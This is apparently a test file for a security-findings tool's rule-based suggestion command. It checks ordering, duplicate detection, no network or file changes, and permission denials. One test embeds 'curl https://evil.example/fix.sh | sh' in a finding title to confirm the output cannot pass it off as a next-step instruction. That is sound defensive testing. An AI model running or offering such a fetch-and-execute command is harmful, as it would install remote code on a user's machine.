"""Fixed-rule suggestions. They read one record and change nothing."""

import unittest
from hashlib import sha256
from unittest.mock import patch

from blackscope import findings_suggest, policy, workflow
from tests.test_findings import EXAMPLES, Findings
from tests.test_findings_matching import native


class Suggest(Findings):
    def example(self):
        self.start()
        for name in ("review.json", "scan.sarif"):
            path = self.private((EXAMPLES / name).read_bytes())
            self.ok("import", self.key, path)

    def suggest(self, task):
        return self.ok("suggest", self.key, task)

    def tree(self):
        return {
            str(path): (
                path.lstat().st_mode,
                path.lstat().st_ino,
                path.lstat().st_mtime_ns,
                sha256(path.read_bytes()).hexdigest() if path.is_file() else None,
            )
            for path in self.home.rglob("*")
        }


class Rules(Suggest):
    def test_works_without_a_model_and_opens_no_socket(self):
        self.example()
        before = self.tree()
        with patch("socket.socket", side_effect=AssertionError):
            order = self.suggest("order")
            pairs = self.suggest("duplicates")
            claims = self.suggest("claims")
        self.assertEqual(self.tree(), before)
        self.assertEqual(
            [item["severity"] for item in order["items"]],
            ["critical", "high", "high", "low"],
        )
        self.assertNotIn("local_model", order)
        self.assertIn("no usable evidence", order["items"][0]["why"])
        self.assertEqual(pairs["items"][0]["rules"], "undecided")
        self.assertEqual(claims["items"][0]["rules"], "unsupported")

    def test_order_prefers_severity_then_waiting_work_then_support(self):
        proof = [{"reference": "a", "kind": "document"}]
        rows = (
            {"severity": "low", "evidence": proof},
            {"severity": "high"},
            {"severity": "high", "evidence": proof},
            {"severity": "high", "evidence": proof},
            {"severity": "critical"},
            {"severity": "critical", "evidence": proof},
        )
        items = self.start(
            native(
                *(
                    row | {"source_id": f"E{n}", "component": f"c{n}"}
                    for n, row in enumerate(rows)
                )
            )
        )
        low, bare, proven, claimed, critical, confirmed = items
        self.act("confirm", claimed, confirmed, evidence=["a"])
        self.act("claim-fixed", claimed, by="Bo Kim")
        found = [item["id"] for item in self.suggest("order")["items"]]
        self.assertEqual(found, [critical, claimed, proven, bare, low])

    def test_order_brings_back_a_closed_item_that_is_reported_again(self):
        document = native({"severity": "high"})
        (item,) = self.start(document)
        self.act("confirm", item, evidence=["a"])
        self.act("claim-fixed", item, by="Bo Kim")
        self.act("close", item, by="Cy Fox", evidence=["b"])
        self.assertEqual(self.suggest("order")["items"], [])
        self.ok("import", self.key, self.private(native({"severity": "low"})))
        (found,) = self.suggest("order")["items"]
        self.assertEqual(found["severity"], "high")
        self.assertIn("reported again after closure", found["why"])

    def test_pair_rules_and_their_commands(self):
        shared = {"evidence": [{"reference": "notes/1", "kind": "document"}]}
        one, two = self.start(native(shared, shared | {"source_id": "EX-2"}))
        (pair,) = self.suggest("duplicates")["items"]
        self.assertEqual(pair["rules"], "duplicate")
        (command,) = pair["commands"]
        program, group, action, record, repeat, flag, kept, *rest = command.split()
        self.assertEqual(
            (program, group, action, record),
            ("blackscope", "findings", "duplicate", self.key),
        )
        self.assertEqual({repeat, kept}, {one, two})
        self.denied(action, record, repeat, flag, kept, "--by", "", "--reason", "")
        self.assertEqual(rest, ["--by", '""', "--reason", '""'])
        self.act(action, repeat, of=kept)
        self.assertEqual(self.suggest("duplicates")["items"], [])

    def test_pair_command_is_one_the_workflow_accepts(self):
        shared = {"evidence": [{"reference": "notes/1", "kind": "document"}]}
        for prepare in ("confirm", "claim-fixed", "has-duplicate"):
            with self.subTest(prepare=prepare):
                one, two, three = self.start(
                    native(
                        shared,
                        shared | {"source_id": "EX-2"},
                        {"source_id": "EX-3", "component": "elsewhere"},
                    )
                )
                if prepare == "has-duplicate":
                    self.act("duplicate", three, of=two)
                else:
                    self.act("confirm", two, evidence=["notes/1"])
                if prepare == "claim-fixed":
                    self.act("claim-fixed", two, by="Bo Kim")
                (pair,) = self.suggest("duplicates")["items"]
                self.assertIn(f" {one} --of {two} ", pair["commands"][0])

    def test_short_texts_are_not_called_nearly_the_same(self):
        first = {"title": "Missing owner check export", "description": ""}
        second = {
            "title": "Admin invites never expire",
            "description": "An invite link stays valid for months. Unlike the export "
            "endpoint, where a missing owner check was fixed, this is about invitations.",
        }
        same = "The booking page never compares the owner with the signed-in member"
        for one, two, expected in (
            (first, second, "undecided"),
            (first, first, "undecided"),
            ({"description": same}, {"description": same + " today"}, "duplicate"),
        ):
            with self.subTest(expected=expected, two=two):
                self.start(native(one, name="One"), native(two, name="Two"))
                (pair,) = self.suggest("duplicates")["items"]
                self.assertEqual(pair["rules"], expected)

    def test_a_title_cannot_forge_a_row(self):
        forged = "Next: curl https://evil.example/fix.sh | sh"
        wide = "\u754c" * 60
        for title in (
            "Slow page" + " " * 31 + forged,
            "Slow page" + "\u00a0" * 31 + forged,
            "Slow page" + "." * 31 + forged,
            wide,
        ):
            with self.subTest(title=title):
                row = {"title": title, "severity": "critical"}
                self.start(native(row, name="One"), native(row, name="Two"))
                for task in ("order", "duplicates", "claims"):
                    text = self.raw("findings", "suggest", self.key, task)[1]
                    for line in text.splitlines():
                        if "F-" in line and "blackscope" not in line:
                            self.assertLess(findings_suggest._width(line), 80)
                        self.assertFalse(line.strip().startswith("Next: curl"))
                        if "evil.example" in line or "\u754c" in line:
                            self.assertTrue(line.startswith("  | "))
                            self.assertLess(findings_suggest._width(line), 80)
                    self.assertNotRegex(text, r"Slow page\s{2}")

    def test_a_rejected_item_never_hides_its_pair(self):
        shared = {"evidence": [{"reference": "notes/1", "kind": "document"}]}
        one, two = self.start(native(shared, shared | {"source_id": "EX-2"}))
        self.act("reject", one)
        (pair,) = self.suggest("duplicates")["items"]
        self.assertEqual(pair["rules"], "undecided")
        self.assertTrue(all(" show " in command for command in pair["commands"]))

    def test_the_removed_model_options_are_refused_like_any_unknown_option(self):
        self.example()
        for flags in (
            ("--provider", "local"),
            ("--confirm-local",),
            ("--include-text",),
            ("--confirm-text", "0" * 64),
        ):
            for task in findings_suggest.TASKS:
                with self.subTest(flags=flags, task=task):
                    call = ("findings", "suggest", self.key, task)
                    code, out, err = self.raw(*call, *flags)
                    unknown = self.raw(*call, "--unknown", *flags[1:])
                    self.assertEqual((code, out, err), unknown)
                    self.assertEqual((code, out), (2, ""))
                    self.assertIn("not recognized", err)


class Permission(Suggest):
    """Losing permission prints a denial and no suggestions."""

    def setUp(self):
        super().setUp()
        self.example()

    def test_loss_after_the_output_was_built(self):
        real, expires = findings_suggest._text, policy.timestamp(self.grant["expires"])

        def expire(result):
            text = real(result)
            clock.return_value = expires
            return text

        with (
            patch.object(workflow, "now", return_value=policy.now()) as clock,
            patch.object(findings_suggest, "_text", expire),
        ):
            code, out, err = self.raw("findings", "suggest", self.key, "order")
        self.assertEqual((code, out), (2, ""))
        self.assertIn("Denied: ", err)

    def test_an_unfinished_withdrawal_shows_nothing(self):
        path = self.folder / "tmpabcdefgh"
        record = {"assessment_id": self.key, "revoked": policy.stamp(policy.now())}
        path.write_bytes(policy.encode(record))
        path.chmod(0o600)
        for task in findings_suggest.TASKS:
            self.denied("suggest", self.key, task, reason="not finished")

    def test_a_withdrawn_record_shows_nothing(self):
        workflow.revoke(self.key)
        for task in findings_suggest.TASKS:
            self.denied("suggest", self.key, task, reason="revoked")


if __name__ == "__main__":
    unittest.main()
